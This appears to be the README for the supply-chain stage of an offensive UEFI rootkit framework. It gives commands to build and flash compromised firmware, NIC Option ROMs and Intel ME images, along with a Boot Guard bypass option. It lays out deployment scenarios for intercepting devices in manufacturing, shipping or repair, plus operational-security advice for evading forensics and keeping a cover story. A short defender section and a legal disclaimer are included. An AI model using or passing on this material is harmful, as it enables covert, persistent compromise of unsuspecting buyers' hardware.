# Stage 0: Supply Chain Implantation

## Overview

**Stage 0 is the PRIMARY deployment method** for this UEFI rootkit framework. All other stages (OS infection, ESP hijack) are fallback methods used only when supply chain access is unavailable.

Supply chain implantation provides firmware-level persistence that:
- Executes before UEFI DXE phase (Ring -2/-3)
- Survives OS reinstalls, Secure Boot, TPM measurements, and disk encryption
- Leaves zero software artifacts detectable by OS or EDR
- Can only be identified via hardware forensics (SPI flash dump analysis)

## Directory Structure

```
stage0_supply_chain/
├── firmware_builder/
│   └── build_supply_chain_firmware.sh    # Main supply chain package builder
├── me_implant/
│   └── me_modifier.py                    # Intel ME firmware modifier
├── deployment_tools/                     # (Generated during build)
├── DEPLOYMENT_PRIORITY.md                # Comprehensive deployment guide
└── README.md                             # This file
```

## Deployment Vectors

### 1. SPI Flash Firmware Injection (Ring -2)
Embed DXE and SMM implants directly into firmware image.

**Advantages**:
- Executes before OS loader and security software
- Survives Secure Boot (if Boot Guard bypassed)
- Persists through OS reinstalls
- No OS-level forensic artifacts

**Tools**: `firmware_builder/build_supply_chain_firmware.sh`

### 2. PCI Option ROM Embedding (Ring -2)
Embed UEFI payloads into NIC/GPU Option ROMs.

**Advantages**:
- Survives BIOS updates (Option ROMs rarely updated by OEMs)
- Lower scrutiny than main BIOS region
- Device-specific targeting
- Independent of main firmware

**Tools**: `../../utils/gen_oprom.py`

### 3. Intel ME Firmware Modification (Ring -3)
Modify Management Engine firmware for pre-BIOS execution.

**Advantages**:
- Executes before BIOS/UEFI (earliest possible)
- Isolated from OS and hypervisor
- Independent network stack
- Nearly impossible to detect from OS

**Tools**: `me_implant/me_modifier.py`

## Quick Start

### Build Complete Supply Chain Package

```bash
# From project root
./run.sh supply-chain

# Or directly
cd stage0_supply_chain/firmware_builder
./build_supply_chain_firmware.sh
```

### Package Contents

After building, you'll get:

```
output_YYYYMMDD_HHMMSS/
├── supply_chain_implant_YYYYMMDD_HHMMSS/
│   ├── firmware/
│   │   ├── firmware_final.bin         # Compromised firmware (DXE + SMM)
│   │   └── firmware_implanted.bin     # Intermediate (pre-Boot Guard bypass)
│   ├── option_roms/
│   │   ├── intel_i210.rom            # Intel I210 NIC Option ROM
│   │   ├── realtek_rtl8168.rom       # Realtek RTL8168 NIC
│   │   └── intel_i350.rom            # Intel I350 NIC
│   ├── tools/
│   │   └── flash_spi                 # SPI flashing tool
│   ├── docs/
│   │   └── DEPLOYMENT.txt            # Field deployment instructions
│   └── MANIFEST.txt                  # Package manifest
```

## Deployment Scenarios

### Scenario A: Manufacturing Line Access

**Context**: Access to OEM manufacturing facility or contract manufacturer

**Deployment**:
1. Intercept device during production
2. Flash compromised firmware before OS installation
3. Device ships to customer with implant pre-installed
4. Customer receives seemingly legitimate device

**Tools Required**:
- SPI programmer (CH341A, Bus Pirate, Dediprog)
- Compromised firmware from package
- 2-5 minutes access time

### Scenario B: Logistics Interdiction

**Context**: Interception during shipping/transit

**Deployment**:
1. Intercept package during transit
2. Open device and connect SPI programmer
3. Flash compromised firmware
4. Reseal device and continue shipping
5. Customer receives package unaware of modification

**Tools Required**:
- Portable SPI programmer
- Tamper-evident seal replacement
- 5-10 minutes access time

### Scenario C: Repair Facility Access

**Context**: Access to authorized repair center

**Deployment**:
1. Device arrives for legitimate repair
2. Flash compromised firmware during service
3. Complete original repair work
4. Return device to customer
5. Implant persists through device lifetime

**Tools Required**:
- Repair center access/insider
- SPI programmer (already available for repairs)
- No additional time (done during normal service)

### Scenario D: Pre-Deployment Corporate Staging

**Context**: Enterprise procurement with staging period

**Deployment**:
1. Intercept devices during corporate staging
2. Modify firmware before deployment to users
3. Devices distributed to employees with implants
4. Organization-wide compromise via supply chain

**Tools Required**:
- Access to corporate IT staging area
- SPI programmer
- Batch processing capability

## Technical Implementation

### SPI Flash Firmware Injection

```bash
# Step 1: Prepare pristine firmware
# Extract from device or obtain from vendor

# Step 2: Build compromised firmware
./build_supply_chain_firmware.sh
# Select option 1: Build complete supply chain package
# Provide pristine firmware path

# Step 3: Deploy to device
cd output_*/supply_chain_implant_*/
sudo ./tools/flash_spi --write firmware/firmware_final.bin

# Verify device boots normally
```

### Option ROM Deployment

```bash
# Generate compromised Option ROM
python3 ../../utils/gen_oprom.py \
    --payload ../../stage2_uefi_payload/ImplantDxe.efi \
    --output custom_nic.rom \
    --vendor 0x8086 \
    --device 0x1533

# Flash to device Option ROM region
flashrom -p internal -w custom_nic.rom -c "I210"
```

### Intel ME Modification

```bash
# Analyze ME firmware
python3 me_implant/me_modifier.py --analyze me_region.bin

# Create ME implant
python3 me_implant/me_modifier.py --create-implant me_implant.mod

# Modify ME firmware (placeholder - requires ME-specific implementation)
python3 me_implant/me_modifier.py \
    --modify me_region.bin \
    --implant me_implant.mod \
    --output modified_me.bin
```

## Persistence Verification

After deployment, verify implant activation:

### Boot Process
1. Device powers on normally
2. POST completes without errors
3. No UEFI warnings or anomalies
4. OS boots normally
5. All hardware functions properly

### Implant Confirmation
- Check for NVRAM variable: `SysFwUpdate` (via `efibootmgr -v` or UEFI shell)
- Monitor SMBus traffic for heartbeat signals
- Observe SMI latency (should show periodic activity)

### Persistence Tests
- Reinstall OS → Implant survives
- Enable Secure Boot → Implant executes (if Boot Guard bypassed)
- Full disk encryption → Implant unaffected
- BIOS update → Implant may survive (depends on update scope)

## Detection and Mitigation

### Detection Methods (for Defenders)

**Hardware-Level** (Most Effective):
```bash
# Physical SPI flash dump
flashrom -p internal -r current_firmware.bin

# Compare hash against known-good
sha256sum current_firmware.bin
# Compare with vendor-provided hash

# CHIPSEC firmware integrity
python chipsec_main.py -m common.bios_wp
python chipsec_main.py -m common.bios_smi
```

**Firmware-Level**:
```bash
# TPM PCR baseline comparison
tpm2_pcrread sha256:0,1,2,3,4,5,6,7

# Boot Guard verification (if enabled)
# Check FIT table for ACM presence

# Option ROM verification
python chipsec_main.py -m common.pcirom
```

**Software-Level** (Limited Effectiveness):
- CHIPSEC runtime checks (can be bypassed by SMM)
- fwupd firmware scanning (can be evaded)
- Behavioral anomaly detection (SMI latency monitoring)

### Mitigation Strategies (for Defenders)

**Supply Chain Security**:
1. Verify firmware signatures at deployment
2. Implement tamper-evident seals on devices
3. Use hardware root of trust (TPM 2.0)
4. Monitor firmware update events
5. Maintain chain of custody documentation

**Hardware Protection**:
1. Enable Intel Boot Guard (production fuses)
2. Lock SPI flash write protection (BIOS_WE, BLE bits)
3. Enable BIOS write protection
4. Use platforms with verified boot

**Procurement Controls**:
1. Source devices from trusted vendors only
2. Verify firmware before deployment
3. Implement device quarantine period
4. Establish firmware baseline for comparison
5. Random sampling for firmware verification

## Operational Security

### Pre-Deployment
- Secure firmware images (encrypt, wipe after use)
- Use air-gapped build systems
- Sanitize deployment tools
- Document authorization and legal approval

### During Deployment
- Minimize time on-site (2-10 minutes)
- Use portable, concealable equipment
- Leave no forensic evidence (fingerprints, tool marks)
- Maintain plausible cover story

### Post-Deployment
- Wipe deployment tools securely
- Delete firmware images (secure wipe)
- Document implant location for C2 tracking
- Avoid network-level indicators

## Legal and Ethical Considerations

**Authorized Use Only**:
- Supply chain interdiction requires explicit legal authorization
- Document all deployment activities
- Maintain proper chain of custody
- Follow Rules of Engagement (ROE)
- Respect jurisdictional boundaries

**Research and Education**:
- Demonstrate supply chain vulnerabilities
- Improve defensive capabilities
- Advance firmware security research
- Train blue team personnel on detection methods

## Comparison with Runtime Infection

| Factor | Supply Chain (Stage 0) | Runtime (Stage 1/2) |
|--------|------------------------|---------------------|
| **Execution Level** | Ring -2/-3 (SMM/ME) | Ring 0/3 (Kernel/User) |
| **Detection** | Hardware forensics | EDR, AV, behavioral |
| **Persistence** | Firmware (permanent) | OS (can be removed) |
| **Secure Boot** | Executes before | Blocked |
| **TPM** | Can bypass | Detected in PCRs |
| **OS Reinstall** | Survives | Removed |
| **Disk Encryption** | Not affected | Can block access |
| **Deployment Window** | Manufacturing/logistics | Any time (riskier) |

## Tools Reference

### build_supply_chain_firmware.sh
**Purpose**: Build complete supply chain deployment package

**Usage**:
```bash
./build_supply_chain_firmware.sh
# Interactive menu with options:
# 1. Build complete package
# 2. Inject firmware implants only
# 3. Generate Option ROMs only
# 4. Apply Boot Guard bypass
# 5. Check prerequisites
```

### me_modifier.py
**Purpose**: Analyze and modify Intel ME firmware

**Usage**:
```bash
# Analyze ME structure
python3 me_modifier.py --analyze me_region.bin

# Create implant template
python3 me_modifier.py --create-implant implant.mod

# Modify ME firmware
python3 me_modifier.py --modify me_region.bin --implant implant.mod --output modified.bin
```

### gen_oprom.py
**Purpose**: Generate compromised PCI Option ROMs

**Usage**:
```bash
python3 ../../utils/gen_oprom.py \
    --payload ImplantDxe.efi \
    --output device.rom \
    --vendor 0x8086 \
    --device 0x1533
```

## Further Reading

- `DEPLOYMENT_PRIORITY.md` - Comprehensive deployment architecture
- `../../DETECTION_AND_MITIGATION.md` - Detection methods and countermeasures
- `../stage3_firmware_injection/` - Lower-level firmware tools
- `../stage2_uefi_payload/` - UEFI implant source code

## Conclusion

**Stage 0 Supply Chain Implantation** represents the highest-priority deployment method in modern APT operations. By compromising devices during manufacturing, logistics, or repair, attackers achieve:

✅ Maximum persistence (survives OS reinstalls, updates, encryption)
✅ Minimal detection risk (hardware forensics required)
✅ Earliest execution (before security software loads)
✅ Complete OS compromise (Ring -2/-3 access)

All other deployment methods (OS infection, bootloader hijack) should be considered fallbacks for scenarios where supply chain access is unavailable.
